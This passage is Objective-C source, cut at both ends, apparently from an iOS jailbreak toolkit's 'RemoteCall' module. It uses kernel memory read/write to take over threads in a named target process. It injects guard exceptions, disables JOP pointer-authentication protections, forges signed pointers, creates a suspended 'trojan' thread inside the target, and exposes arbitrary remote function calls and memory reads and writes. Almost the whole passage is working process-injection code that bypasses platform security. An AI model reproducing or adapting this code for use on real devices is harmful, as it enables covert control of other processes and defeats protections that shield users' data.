        printf("(rc) no usable target thread; aborting without TRO swap\n");
        fflush(stdout);
        [self destroyRemoteCall];
        return -1;
    }
    for (int ci = 0; ci < candidateCount && successThreadCount < 1; ci++) {
        uint64_t currThread = candidates[ci];
        [self saveInjectedTargetStateForThread:currThread];
        if (![self setExceptionPortOnThread:firstExceptionPort forThread:currThread useMigFilterBypass:useMigFilterBypass]) {
            printf("(rc) Set exception port on thread:0x%llx failed\n", (unsigned long long)currThread);
            fflush(stdout);
            [self restoreInjectedThreadState];
            continue;
        }
        uint64_t installedTro = thread_get_t_tro(currThread);
        uint64_t installedActions = installedTro ? ds_kread64(installedTro + 0x30) : 0;
        uint64_t installedGuardPort = installedActions ? ds_kread64(installedActions + 12ULL * 0x20ULL) : 0;
        printf("(rc) target tro=0x%llx actions=0x%llx guard_port=0x%llx expect=0x%llx\n",
               (unsigned long long)installedTro, (unsigned long long)installedActions,
               (unsigned long long)installedGuardPort, (unsigned long long)_firstExceptionPortAddr);
        fflush(stdout);
        if (!installedActions || installedGuardPort != _firstExceptionPortAddr) {
            printf("(rc) target exception action not installed; skipping thread\n");
            fflush(stdout);
            [self restoreInjectedThreadState];
            continue;
        }
        if (!injectguardexc(currThread, guardCode)) {
            printf("(rc) Inject EXC_GUARD on thread:0x%llx failed, not injecting\n", (unsigned long long)currThread);
            fflush(stdout);
            [self restoreInjectedThreadState];
            continue;
        }
        _trojanThreadAddr = currThread;
        successThreadCount++;
        [_threadList addObject:@(currThread)];
        printf("(rc) Inject EXC_GUARD on thread:0x%llx OK\n", (unsigned long long)currThread);
        fflush(stdout);
    }
    
    if(useMigFilterBypass)
        mig_bypass_pause();
    
    printf("(rc) Valid threads: %d\n", validThreadCount);
    printf("(rc) Injected threads: %d\n", successThreadCount);
    
    if (_threadList.count == 0) {
        printf("(rc) Exception injection failed. Aborting.\n");
        [self destroyRemoteCall];
        return -1;
    }
    
    excmsg exc;
    if(!waitexc(firstExceptionPort, &exc, 10000, false)) {
        printf("(rc) Failed to receive first exception\n");
        [self destroyRemoteCall];
        return -1;
    }
    
    memcpy(&_originalState, &exc.threadState, sizeof(arm_thread_state64_internal));
    
    for (NSNumber *thread in _threadList) {
        clearguardexc(thread.unsignedLongLongValue);
    }
    printf("(rc) Finish clearing EXC_GUARD from all other threads...\n");
    
    excmsg exc2;
    int desiredTimeout = 1500;
    while (waitexc(firstExceptionPort, &exc2, desiredTimeout, false)) {
        statereply(&exc2, &exc2.threadState);
    }
    
    uint64_t trojanMemTemp = nativestrip((uint64_t)exc.threadState.__sp) - 0x4000ULL;
    printf("(rc) trojanMemTemp: 0x%llx\n", trojanMemTemp);
    fflush(stdout);
    
    _vmMap = task_get_vm_map(_taskAddr);
    printf("(rc) vmMap: 0x%llx\n", _vmMap);
    fflush(stdout);

    // Match wh1te4ever / pre-OOP Lara: use a low fake PC gate so the first
    // parked exception is EXC_BAD_ACCESS, not EXC_BREAKPOINT.
    uint64_t firstThreadParkTrap = FAKE_PC_TROJAN_CREATOR;
    _firstThreadReturnTrap = FAKE_LR_TROJAN_CREATOR;
    _secondThreadReturnTrap = FAKE_LR_TROJAN;

    _originalThreadNeedsRestore = true;

    uint64_t probePid = 0;
    if (_liveContainerRuntime) {
        uint64_t noArgs[1] = {0};
        probePid = [self doRemoteCallWithPendingException:&exc
                                                  timeout:100
                                            exceptionPort:firstExceptionPort
                                                 lrMarker:_firstThreadReturnTrap
                                             functionName:"getpid"
                                          functionPointer:getpid
                                                     args:noArgs
                                                 argCount:0];
    } else {
        arm_thread_state64_internal parkState = exc.threadState;
        [self signState:_trojanThreadAddr withState:&parkState pc:firstThreadParkTrap lr:_firstThreadReturnTrap];
        if (!statereply(&exc, &parkState)) {
            [self destroyRemoteCall];
            return -1;
        }

        probePid = RemoteArbCallTempWithTimeout(100, self, getpid);
    }
    if (!probePid) {
        [self destroyRemoteCall];
        return -1;
    }
    
    uint64_t threadStartTrap = FAKE_PC_TROJAN;
    uint64_t remoteCrashSigned = remotepac(_trojanThreadAddr, threadStartTrap, 0);
    printf("(rc) remoteCrashSigned: 0x%llx\n", remoteCrashSigned);
    fflush(stdout);
    if (!remoteCrashSigned) {
        [self destroyRemoteCall];
        return -1;
    }
    uint64_t createThreadRet = RemoteArbCallTempWithTimeout(100, self, pthread_create_suspended_np, trojanMemTemp, 0, remoteCrashSigned, 0);
    
    printf("(rc) trojanMemTemp: 0x%llx\n", trojanMemTemp);
    uint64_t pthreadAddr    = self[trojanMemTemp].value64;
    printf("(rc) pthreadAddr: 0x%llx\n", pthreadAddr);
    if (createThreadRet != 0 || !pthreadAddr) {
        [self destroyRemoteCall];
        return -1;
    }
    uint64_t callThreadPort = RemoteArbCallTempWithTimeout(100, self, pthread_mach_thread_np, pthreadAddr);
    printf("(rc) callThreadPort: 0x%llx\n", callThreadPort);
    if (!callThreadPort) {
        [self destroyRemoteCall];
        return -1;
    }
    _callThreadAddr = rc_task_get_ipc_port_kobject(_taskAddr, (mach_port_t)callThreadPort);
    if (!_callThreadAddr) {
        [self destroyRemoteCall];
        return -1;
    }
    
    if(useMigFilterBypass)
        mig_bypass_resume();
    
    if (![self setExceptionPortOnThread:secondExceptionPort forThread:_callThreadAddr useMigFilterBypass:useMigFilterBypass]) {
        printf("(rc) Failed set exc port on new thread, retrying...\n");
        int retryDummyErr = pthread_create_suspended_np(&dummyThread, NULL, (void *(*)(void *))dummyFunc, NULL);
        if (retryDummyErr != 0 || !dummyThread) {
            if(useMigFilterBypass)
                mig_bypass_pause();
            [self destroyRemoteCall];
            return -1;
        }
        _dummyThreadMach = pthread_mach_thread_np(dummyThread);
        if (_dummyThreadMach == MACH_PORT_NULL) {
            pthread_cancel(dummyThread);
            if(useMigFilterBypass)
                mig_bypass_pause();
            [self destroyRemoteCall];
            return -1;
        }
        _dummyThreadAddr = rc_task_get_ipc_port_kobject(task_self(), _dummyThreadMach);
        _dummyThreadTro  = thread_get_t_tro(_dummyThreadAddr);
        if (!_dummyThreadAddr || !_dummyThreadTro) {
            pthread_cancel(dummyThread);
            if(useMigFilterBypass)
                mig_bypass_pause();
            [self destroyRemoteCall];
            return -1;
        }
        sleep(1);
        if (![self setExceptionPortOnThread:secondExceptionPort forThread:_callThreadAddr useMigFilterBypass:useMigFilterBypass]) {
            if(useMigFilterBypass)
                mig_bypass_pause();
            [self destroyRemoteCall];
            return -1;
        }
    }
    
    if(useMigFilterBypass)
        mig_bypass_pause();
    
    printf("(rc) All good! Resuming trojan thread...\n");
    
    uint64_t ret = RemoteArbCallTempWithTimeout(100, self, thread_resume, callThreadPort);
    if (ret != 0) {
        printf("(rc) Couldn't resume new thread, falling back to original\n");
        _creatingExtraThread = false;
    } else {
        _creatingExtraThread = true;
    }
    
    if (_creatingExtraThread) {
        printf("(rc) New thread created, resuming original\n");
        //restore_trojan_thread(&_originalState);
        [self restoreTrojanThreadWithState:&_originalState];
        _trojanThreadAddr = _callThreadAddr;
    }
    printf("(rc) Original thread restored\n");
    
    _pid = (int)RemoteArbCallWithTimeout(100, self, getpid);
    printf("(rc) Task pid: %d\n", _pid);
    if (_pid <= 0) {
        [self destroyRemoteCall];
        return -1;
    }
    
    _trojanMem = RemoteArbCallWithTimeout(100, self, mmap, 0, PAGE_SIZE, VM_PROT_READ | VM_PROT_WRITE, MAP_PRIVATE | MAP_ANON, (uint64_t)-1, 0);
    if (!_trojanMem || _trojanMem == UINT64_MAX) {
        _trojanMem = 0;
        [self destroyRemoteCall];
        return -1;
    }
    
    RemoteArbCallWithTimeout(100, self, memset, _trojanMem, 0, PAGE_SIZE);
    
    _success = true;
    printf("(rc) Finished successfully\n");
    
    return 0;
}


// Terminus-style session init for iOS 27 (24A435) over libkrw F2.
- (int)initRemoteCallTerminusForProcess:(const char *)process useMigFilterBypass:(BOOL)useMigFilterBypass {
    (void)useMigFilterBypass;
    if (!process || process[0] == '\0') return -1;
    _liveContainerRuntime = islcruntime();
    uint64_t procAddr = proc_find_by_name(process);
    if (!procAddr) {
        printf("(rc.term) Unable to find process: %s\n", process);
        return -1;
    }
    _taskAddr = proc_task(procAddr);
    if (!_taskAddr) return -1;
    _pid = (int)ds_kread32(procAddr + off_proc_p_pid);
    _vmMap = task_get_vm_map(_taskAddr);
    printf("(rc.term) process=%s proc=0x%llx task=0x%llx pid=%d vmMap=0x%llx\n",
           process, (unsigned long long)procAddr, (unsigned long long)_taskAddr,
           _pid, (unsigned long long)_vmMap);
    fflush(stdout);

    rc_term_session_t *s = (rc_term_session_t *)calloc(1, sizeof(*s));
    if (!s) return -1;
    s->task = _taskAddr;
    _termSession = s;
    self.threadList = [NSMutableArray new];

    s->exPort = createexcport();
    if (!s->exPort) {
        printf("(rc.term) exception port creation failed\n");
        [self destroyRemoteCall];
        return -1;
    }
    _firstExceptionPort = s->exPort;

    if (!rc_excguard_acquire(_taskAddr, _pid, &_targetExcGuardOriginal)) {
        printf("(rc.term) disable exc_guard kill failed\n");
        [self destroyRemoteCall];
        return -1;
    }
    _targetExcGuardSaved = true;

    void *dummyFunc = dlsym(RTLD_DEFAULT, "getpid");
    pthread_t dummyThread = NULL;
    if (!dummyFunc || pthread_create_suspended_np(&dummyThread, NULL,
            (void *(*)(void *))dummyFunc, NULL) != 0 || !dummyThread) {
        printf("(rc.term) dummy thread create failed\n");
        [self destroyRemoteCall];
        return -1;
    }
    mach_port_t dummyMach = pthread_mach_thread_np(dummyThread);
    uint64_t dbgTaskSelf = task_self();
    printf("(rc.term) dbg selfTask=0x%llx dummyMach=%u\n", (unsigned long long)dbgTaskSelf, (unsigned)dummyMach);
    fflush(stdout);
    uint64_t dummyAddr = dummyMach ? rc_task_get_ipc_port_kobject(dbgTaskSelf, dummyMach) : 0;
    uint64_t dummyTro = dummyAddr ? ds_kread64(dummyAddr + off_thread_t_tro) : 0;
    mach_port_t threadSelf = mach_thread_self();
    uint64_t selfAddr = rc_task_get_ipc_port_kobject(dbgTaskSelf, threadSelf);
    uint32_t selfCtid = selfAddr ? ds_kread32(selfAddr + off_thread_ctid) : 0;
    if (threadSelf != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), threadSelf);
    if (!dummyAddr || !dummyTro || !selfAddr || !selfCtid) {
        printf("(rc.term) dummy/self thread resolution failed dummy=0x%llx tro=0x%llx self=0x%llx ctid=0x%x\n",
               (unsigned long long)dummyAddr, (unsigned long long)dummyTro,
               (unsigned long long)selfAddr, selfCtid);
        pthread_cancel(dummyThread);
        [self destroyRemoteCall];
        return -1;
    }
    _dummyThread = dummyThread;
    _dummyThreadMach = dummyMach;
    _dummyThreadAddr = dummyAddr;
    _dummyThreadTro = dummyTro;
    _selfThreadAddr = selfAddr;
    _selfThreadCtid = selfCtid;
    printf("(rc.term) dummy=0x%llx dummyTro=0x%llx self=0x%llx ctid=0x%x\n",
           (unsigned long long)dummyAddr, (unsigned long long)dummyTro,
           (unsigned long long)selfAddr, selfCtid);
    fflush(stdout);

    // Choose a runnable target thread with valid kstack; prefer active-on-CPU.
    uint64_t firstThread = 0;
    if (!ds_kread64_checked(_taskAddr + off_task_threads_next, &firstThread) || !rc_is_kernel_ptr(firstThread)) {
        printf("(rc.term) failed to read task threads list\n");
        [self destroyRemoteCall];
        return -1;
    }
    uint64_t activeCands[8]; int activeN = 0;
    uint64_t runCands[8]; int runN = 0;
    uint64_t anyCands[8]; int anyN = 0;
    uint64_t scan = firstThread;
    for (int i = 0; i < 64 && rc_is_kernel_ptr(scan); i++) {
        if (rc_thread_is_blacklisted(scan)) {
            uint64_t nextSkip = 0;
            if (!ds_kread64_checked(scan + off_thread_task_threads_next, &nextSkip)) break;
            if (!rc_is_kernel_ptr(nextSkip) || rc_same_ptr(nextSkip, scan) || rc_same_ptr(nextSkip, _taskAddr + off_task_threads_next)) break;
            scan = nextSkip;
            continue;
        }
        uint64_t tro = thread_get_t_tro(scan);
        if (rc_is_kernel_ptr(tro)) {
            uint64_t ttask = 0;
            if (ds_kread64_checked(tro + off_thread_ro_tro_task, &ttask) && rc_same_ptr(ttask, _taskAddr)) {
                // iOS 27 machine.kstackptr is only populated for the thread
                // currently owning a CPU stack (stack_handoff clears it on
                // switch-out), and the old 0x1f0 state slot is not valid on
                // iOS 27.  Never require kstack/state for candidate selection:
                // any task-owned thread can be used to bootstrap the
                // synthetic worker; prefer the active-on-CPU thread, then one
                // with a live kstack, then the first task thread (main).
                uint64_t kstack = 0;
                bool kstackOk = thread_get_kstackptr_checked(scan, &kstack);
                if (kstackOk && kstack == 0) {
                    for (int r = 0; r < 4; r++) {
                        usleep(1000);
                        kstackOk = thread_get_kstackptr_checked(scan, &kstack);
                        if (!kstackOk || kstack != 0) break;
                    }
                }
                uint64_t cpu = 0, active = 0;
                if (ds_kread64_checked(scan + rc_thread_cpu_offset(), &cpu) && rc_is_kernel_ptr(cpu)) {
                    ds_kread64_checked(cpu + 0x30ULL, &active);
                }
                uint64_t flagsQ = 0; ds_kread64_checked(scan + RC_TERM_THREAD_MACHINE_FLAGS, &flagsQ);
                uint32_t opt32 = off_thread_options ? ds_kread32(scan + off_thread_options) : 0;
                bool inMachExc = (opt32 & 0x8000U) != 0;
                bool kstackValid = kstackOk && rc_is_kernel_ptr(kstack);
                printf("(rc.term) thread[%d]=0x%llx kstack=0x%llx active=0x%llx flagsQ=0x%llx opts=0x%x%s\n",
                       i, (unsigned long long)scan, (unsigned long long)kstack,
                       (unsigned long long)active, (unsigned long long)flagsQ,
                       opt32, inMachExc ? " (in-mach-exception)" : "");
                fflush(stdout);
                if (!inMachExc) {
                    if (rc_same_ptr(active, scan)) {
                        if (activeN < 8) activeCands[activeN++] = scan;
                    } else if (kstackValid) {
                        if (runN < 8) runCands[runN++] = scan;
                    } else if (anyN < 8) {
                        anyCands[anyN++] = scan;
                    }
                }
            }
        }
        uint64_t next = 0;
        if (!ds_kread64_checked(scan + off_thread_task_threads_next, &next)) break;
        if (!rc_is_kernel_ptr(next) || rc_same_ptr(next, scan) || rc_same_ptr(next, _taskAddr + off_task_threads_next)) break;
        scan = next;
    }
    uint64_t target = activeN ? activeCands[0] :
        (runN ? runCands[0] : (anyN ? anyCands[0] : 0));
    if (!target) {
        printf("(rc.term) no usable target thread; aborting before TRO swap\n");
        [self destroyRemoteCall];
        return -1;
    }
    uint64_t targetTro = thread_get_t_tro(target);
    s->thread = target;
    s->tro = targetTro;
    printf("(rc.term) chosen thread=0x%llx tro=0x%llx activeN=%d runN=%d anyN=%d\n",
           (unsigned long long)target, (unsigned long long)targetTro, activeN, runN, anyN);
    fflush(stdout);

    if (!rc_term_disable_user_jop(s, target)) {
        printf("(rc.term) target JOP disable failed; aborting before guard\n");
        [self destroyRemoteCall];
        return -1;
    }

    [self saveInjectedTargetStateForThread:target];
    _trojanThreadAddr = target;
    if (![self setExceptionPortOnThread:s->exPort forThread:target useMigFilterBypass:NO]) {
        printf("(rc.term) setExceptionPortOnThread failed\n");
        [self destroyRemoteCall];
        return -1;
    }
    uint64_t installedTro = thread_get_t_tro(target);
    uint64_t actions = installedTro ? ds_kread64(installedTro + 0x30ULL) : 0;
    uint64_t guardPortRaw = actions ? ds_kread64(actions + 12ULL * 0x20ULL) : 0;
    uint64_t guardPort = rc_unpac39_ptr(guardPortRaw);
    uint64_t expectPort = rc_task_get_ipc_port_object(task_self(), s->exPort);
    printf("(rc.term) action check tro=0x%llx actions=0x%llx guard_port=0x%llx expect=0x%llx\n",
           (unsigned long long)installedTro, (unsigned long long)actions,
           (unsigned long long)guardPort, (unsigned long long)expectPort);
    fflush(stdout);
    if (!actions || guardPort != expectPort) {
        printf("(rc.term) target exception action not installed; aborting\n");
        [self destroyRemoteCall];
        return -1;
    }

    if (!rc_term_inject_guard(s, target, _taskAddr, RC_TERM_GUARD_CODE)) {
        printf("(rc.term) guard injection failed\n");
        [self destroyRemoteCall];
        return -1;
    }
    excmsg firstExc;
    memset(&firstExc, 0, sizeof(firstExc));
    if (!waitexc(s->exPort, &firstExc, 10000, false)) {
        rc_thread_blacklist(target);
        printf("(rc.term) failed to receive first guard exception\n");
        [self destroyRemoteCall];
        return -1;
    }
    if (firstExc.exception != 12) {
        printf("(rc.term) unexpected first exception type=%u\n", firstExc.exception);
        statereply(&firstExc, &firstExc.threadState);
        [self destroyRemoteCall];
        return -1;
    }
    // Consume/clear the guard AST + mach_exc_info now that the guard message
    // has been captured; otherwise the restored thread can take a second
    // guard exception as soon as it returns to user mode.
    if (rc_is_kernel_ptr(target) && rc_same_ptr(thread_get_task(target), _taskAddr)) clearguardexc(target);
    s->original = firstExc.threadState;
    s->haveOriginal = 1;
    s->pending = firstExc;
    s->havePending = 1;
    s->active = 1;
    printf("(rc.term) session ready original_pc=0x%llx sp=0x%llx flags=0x%x\n",
           (unsigned long long)s->original.__pc, (unsigned long long)s->original.__sp,
           s->original.__flags);
    fflush(stdout);

    uint64_t mmapFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "mmap");
    uint64_t memsetFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "memset");
    if (mmapFn && memsetFn) {
        uint64_t margs[6] = {0, PAGE_SIZE, VM_PROT_READ | VM_PROT_WRITE,
                             MAP_PRIVATE | MAP_ANON, (uint64_t)-1, 0};
        uint64_t mem = rc_term_session_call(s, mmapFn, margs, 6, NULL, 0, 10000);
        if (mem && mem != UINT64_MAX) {
            uint64_t zargs[3] = {mem, 0, PAGE_SIZE};
            rc_term_session_call(s, memsetFn, zargs, 3, NULL, 0, 10000);
            _trojanMem = mem;
            printf("(rc.term) scratch mmap=0x%llx\n", (unsigned long long)mem);
        } else {
            printf("(rc.term) scratch mmap failed ret=0x%llx\n", (unsigned long long)mem);
            [self destroyRemoteCall];
            return -1;
        }
    }

    // ---- Cyanide-style synthetic worker thread switch ----
    // The initial session parks a target thread only long enough to create a
    // suspended pthread inside the target. We then install our exception port
    // on that synthetic thread, park it, and restore the original thread so
    // the target's UI/main thread runs normally for the session lifetime.
    uint64_t origThread = s->thread;
    uint64_t origTro = s->tro;
    s->origThread = origThread;
    s->origTro = origTro;
    s->origJopOriginal = s->jopOriginal;
    s->origJopSaved = s->jopSaved;

    uint64_t createFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "pthread_create_suspended_np");
    uint64_t machThreadFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "pthread_mach_thread_np");
    uint64_t resumeFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "thread_resume");
    uint64_t exitFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "pthread_exit");
    uint64_t termFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "thread_terminate");
    uint64_t startFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "getpid");
    int skipSynthetic = g_rc_disable_synthetic_next;
    g_rc_disable_synthetic_next = 0;
    if (skipSynthetic) {
        printf("(rc.term) synthetic switch disabled for this init; using original target thread\n");
        fflush(stdout);
    }
    if (!skipSynthetic && createFn && machThreadFn && resumeFn && startFn && _trojanMem) {
        uint64_t before[128];
        int nbefore = rc_term_snapshot_threads(_taskAddr, before, 128);
        uint64_t cargs[4] = { _trojanMem + 0x100, 0, nativestrip(startFn), 0 };
        uint64_t cret = rc_term_session_call(s, createFn, cargs, 4, NULL, 0, 10000);
        printf("(rc.term) synthetic pthread_create ret=0x%llx before=%d\n",
               (unsigned long long)cret, nbefore);
        fflush(stdout);
        if (cret == 0) {
            uint64_t pthreadVal = [self remoteRead64From:_trojanMem + 0x100];
            uint64_t synthPort = 0;
            if (pthreadVal) {
                uint64_t pargs[1] = { pthreadVal };
                synthPort = rc_term_session_call(s, machThreadFn, pargs, 1, NULL, 0, 10000);
            }
            // Resolve the exact new pthread's kernel thread object from its
            // Mach port first.  The snapshot diff is only a fallback: another
            // target thread can spawn between the two snapshots, which made
            // the guard land on the wrong thread and the synthetic switch
            // time out (synthetic=0 on iPhone14 Pro 27.2.1, #99).
            uint64_t synth = synthPort ? rc_task_get_ipc_port_kobject(_taskAddr, (mach_port_t)synthPort) : 0;
            if (!rc_is_kernel_ptr(synth)) synth = rc_term_find_new_thread(_taskAddr, before, nbefore);
            printf("(rc.term) synthetic thread=0x%llx port=0x%llx pthread=0x%llx\n",
                   (unsigned long long)synth, (unsigned long long)synthPort,
                   (unsigned long long)pthreadVal);
            fflush(stdout);
            if (rc_is_kernel_ptr(synth) && synthPort) {
                uint64_t synthTro = thread_get_t_tro(synth);
                uint64_t synthJopOrig = 0; int synthJopSaved = 0;
                BOOL portOk = NO, jopOk = NO, guardOk = NO;
                if (rc_is_kernel_ptr(synthTro)) {
                    portOk = [self setExceptionPortOnThread:s->exPort forThread:synth useMigFilterBypass:NO];
                    uint64_t stTro = thread_get_t_tro(synth);
                    uint64_t acts = stTro ? ds_kread64(stTro + 0x30ULL) : 0;
                    uint64_t gpRaw = acts ? ds_kread64(acts + 12ULL * 0x20ULL) : 0;
                    uint64_t gp = rc_unpac39_ptr(gpRaw);
                    uint64_t baRaw = acts ? ds_kread64(acts + 1ULL * 0x20ULL) : 0;
                    uint64_t ba = rc_unpac39_ptr(baRaw);
                    uint64_t expect = rc_task_get_ipc_port_object(task_self(), s->exPort);
                    printf("(rc.term) synthetic action tro=0x%llx actions=0x%llx guard_port=0x%llx badacc_port=0x%llx expect=0x%llx\n",
                           (unsigned long long)stTro, (unsigned long long)acts,
                           (unsigned long long)gp, (unsigned long long)ba,
                           (unsigned long long)expect);
                    fflush(stdout);
                    if (!acts || gp != expect || ba != expect) portOk = NO;
                }
                if (portOk) jopOk = rc_term_disable_user_jop_save(synth, &synthJopOrig, &synthJopSaved);
                if (jopOk) guardOk = rc_term_inject_guard(s, synth, _taskAddr, RC_TERM_GUARD_CODE);
                if (portOk && jopOk && guardOk) {
                    excmsg synthExc, origReturn;
                    memset(&synthExc, 0, sizeof(synthExc));
                    memset(&origReturn, 0, sizeof(origReturn));
                    BOOL both = rc_term_resume_synthetic(s, resumeFn, synthPort,
                                                         &synthExc, &origReturn, 4000) ? YES : NO;
                    printf("(rc.term) synthetic resume both=%d\n", both ? 1 : 0);
                    fflush(stdout);
                    if (both) {
                        // Clear the synthetic thread's guard state while it
                        // is parked (its guard message is already captured).
                        if (rc_is_kernel_ptr(synth) && rc_same_ptr(thread_get_task(synth), _taskAddr)) clearguardexc(synth);
                        // Synthetic worker is parked. Clear the original
                        // thread's guard AST/mach_exc_info BEFORE replying
                        // with its original state, or it will immediately
                        // take a second guard exception on return to user.
                        if (rc_is_kernel_ptr(origThread) && rc_same_ptr(thread_get_task(origThread), _taskAddr)) clearguardexc(origThread);
                        BOOL restored = NO;
                        if (s->havePending && rc_term_clear_in_mach_exception(origThread)) {
                            restored = statereply(&s->pending, &s->original) ? YES : NO;
                            if (restored) s->havePending = 0;
                        }
                        if (restored) {
                            // Keep the original thread's JOP-disable bit set
                            // until destroy: restoring machine flags right
                            // after statereply races the kernel's async
                            // exception-reply state conversion and makes
                            // the restored thread fault. s->origJopSaved /
                            // origJopOriginal restore it later.
                            s->jopSaved = 0;
                            s->synthetic = 1;
                            s->synthPort = synthPort;
                            s->thread = synth;
                            s->tro = synthTro;
                            s->original = synthExc.threadState;
                            s->haveOriginal = 1;
                            s->pending = synthExc;
                            s->havePending = 1;
                            s->jopOriginal = synthJopOrig;
                            s->jopSaved = synthJopSaved;
                            _trojanThreadAddr = synth;
                            _callThreadAddr = synth;
                            self.threadList = [NSMutableArray new];
                            [_threadList addObject:@(synth)];
                            [self saveInjectedTargetStateForThread:synth];
                            printf("(rc.term) SWITCHED to synthetic thread=0x%llx orig_pc=0x%llx\n",
                                   (unsigned long long)synth,
                                   (unsigned long long)s->original.__pc);
                            fflush(stdout);
                            // Restore the original thread completely once its
                            // exception reply has settled.  Leaving the
                            // original (often main) thread with the JOP
                            // disable bit or our exception action attached
                            // for the whole session can wedge its user-mode
                            // run loop / performSelectorOnMainThread.
                            usleep(100000);
                            if (rc_term_task_has_thread(_taskAddr, origThread)) {
                                if (s->origJopSaved) {
                                    (void)ds_kwrite64_exact(origThread + RC_TERM_THREAD_MACHINE_FLAGS,
                                                              s->origJopOriginal);
                                    s->origJopSaved = 0;
                                }
                                if (!s->origActionsCleared &&
                                    [self setExceptionPortOnThread:0 forThread:origThread useMigFilterBypass:NO]) {
                                    s->origActionsCleared = 1;
                                }
                            }
                            printf("(rc.term) original thread restored jopCleared=%d actionsCleared=%d\n",
                                   s->origJopSaved ? 0 : 1, s->origActionsCleared);
                            fflush(stdout);
                        } else {
                            printf("(rc.term) synthetic switch: original thread restore FAILED\n");
                        }
                    }
                }
                if (!s->synthetic) {
                    printf("(rc.term) synthetic switch failed (port=%d jop=%d guard=%d); keeping original session\n",
                           portOk, jopOk, guardOk);
                    fflush(stdout);
                    if (synthJopSaved && rc_term_task_has_thread(_taskAddr, synth)) {
                        ds_kwrite64_exact(synth + RC_TERM_THREAD_MACHINE_FLAGS, synthJopOrig);
                    }
                    if (portOk && rc_term_task_has_thread(_taskAddr, synth)) {
                        [self setExceptionPortOnThread:0 forThread:synth useMigFilterBypass:NO];
                    }
                    if (rc_is_kernel_ptr(synth) && rc_same_ptr(thread_get_task(synth), _taskAddr)) clearguardexc(synth);
                    // If the synthetic thread was resumed but did not park,
                    // terminate it through the still-live original session.
                    if (termFn && synthPort && rc_term_task_has_thread(_taskAddr, synth)) {
                        uint64_t targs[1] = { synthPort };
                        (void)rc_term_session_call(s, termFn, targs, 1, NULL, 0, 10000);
                    }
                }
            }
        }
    } else {
        printf("(rc.term) synthetic thread symbols missing; using original thread\n");
    }
    if (!s->synthetic) {
        _trojanThreadAddr = origThread;
        _callThreadAddr = origThread;
        self.threadList = [NSMutableArray new];
        [_threadList addObject:@(origThread)];
    }

    _creatingExtraThread = false;
    _originalThreadNeedsRestore = true;
    _success = true;
    printf("(rc.term) Finished successfully (synthetic=%d thread=0x%llx)\n",
           s->synthetic, (unsigned long long)s->thread);
    fflush(stdout);
    return 0;
}

- (instancetype)initWithProcess:(NSString *)process useMigFilterBypass:(BOOL)useMigFilterBypass {
    self = [super init];
    g_rc_last_init_error = nil;
    self.lastError = nil;
    const char *processName = process.UTF8String;
    int rc;
    @try {
        rc = [self initRemoteCallForProcess:processName useMigFilterBypass:useMigFilterBypass];
    } @catch (NSException *exception) {
        NSLog(@"(rc) initRemoteCallForProcess failed: %@", exception);
        g_rc_last_init_error = exception.description;
        return nil;
    }
    if (rc) {
        NSLog(@"(rc) initRemoteCallForProcess failed");
        g_rc_last_init_error = self.lastError ?: @"RemoteCall init failed";
        return nil;
    }
    g_rc_last_init_error = nil;
    return self;
}

// read/write memory via subscripting
- (RemotePointer *)objectAtIndexedSubscript:(uint64_t)address {
    return [[RemotePointer alloc] initWithRemoteCall:self address:address];
}

@end

@implementation RemotePointer
- (instancetype)initWithRemoteCall:(RemoteCall *)remoteCall address:(NSUInteger)address {
    self = [super init];
    _remoteCall = remoteCall;
    _address = address;
    return self;
}

- (void)setString:(NSString *)string {
    [self.remoteCall remote_write:_address string:string.UTF8String];
}
- (void)setValue8:(uint8_t)val {
    [self.remoteCall remote_write:_address from:&val size:sizeof(val)];
}
- (void)setValue16:(uint16_t)val {
    [self.remoteCall remote_write:_address from:&val size:sizeof(val)];
}
- (void)setValue32:(uint32_t)val {
    [self.remoteCall remote_write:_address from:&val size:sizeof(val)];
}
- (void)setValue64:(uint64_t)val {
    [self.remoteCall remote_write:_address from:&val size:sizeof(val)];
}
- (void)setValueDouble:(CGFloat)val {
    [self.remoteCall remote_write:_address from:&val size:sizeof(val)];
}

- (NSString *)string {
    // I'm lazy to deal with mem leak so I'm just wrapping it to NSString for ARC to do its job
    size_t len = RemoteArbCall(self.remoteCall, strlen, _address);
    char *buf = malloc(len + 1);
    if (!buf) return nil;
    [self.remoteCall remoteRead:_address to:buf size:len];
    buf[len] = '\0';
    NSString *result = @(buf);
    free(buf);
    return result;
}
- (uint8_t)value8 {
    uint8_t val = 0;
    [self.remoteCall remoteRead:_address to:&val size:sizeof(val)];
    return val;
}
- (uint16_t)value16 {
    uint16_t val = 0;
    [self.remoteCall remoteRead:_address to:&val size:sizeof(val)];
    return val;
}
- (uint32_t)value32 {
    uint32_t val = 0;
    [self.remoteCall remoteRead:_address to:&val size:sizeof(val)];
    return val;
}
- (uint64_t)value64 {
    uint64_t val = 0;
    [self.remoteCall remoteRead:_address to:&val size:sizeof(val)];
    return val;
}
- (CGFloat)valueDouble {
    CGFloat val = 0;
    [self.remoteCall remoteRead:_address to:&val size:sizeof(val)];
    return val;
}
@end

uint64_t remote_alloc_str(RemoteCall *proc, const char *str) {
    uint64_t len = strlen(str) + 1;
    if (proc.trojanMemIsStackFallback) {
        uint64_t offset = (proc.trojanMemScratchOffset + 7) & ~7ULL;
        if (offset + len > PAGE_SIZE) {
            RC_IOS16_DEBUG_LOG("(rc.iOS16) stack fallback remote_alloc_str overflow len=0x%llx offset=0x%llx\n", len, offset);
            fflush(stdout);
            return 0;
        }
        uint64_t buf = proc.trojanMem + offset;
        if (![proc remote_write:buf from:str size:len]) {
            RC_IOS16_DEBUG_LOG("(rc.iOS16) stack fallback remote_alloc_str write failed buf=0x%llx len=0x%llx\n", buf, len);
            fflush(stdout);
            return 0;
        }
        proc.trojanMemScratchOffset = offset + len;
        RC_IOS16_DEBUG_LOG("(rc.iOS16) stack fallback remote_alloc_str buf=0x%llx len=0x%llx next=0x%llx str=%s\n",
               buf, len, proc.trojanMemScratchOffset, str);
        fflush(stdout);
        return buf;
    }
    uint64_t buf = RemoteArbCall(proc, malloc, len);
    if (buf) proc[buf].string = @(str);
    return buf;
}

uint64_t remote_sel(RemoteCall *proc, const char *name) {
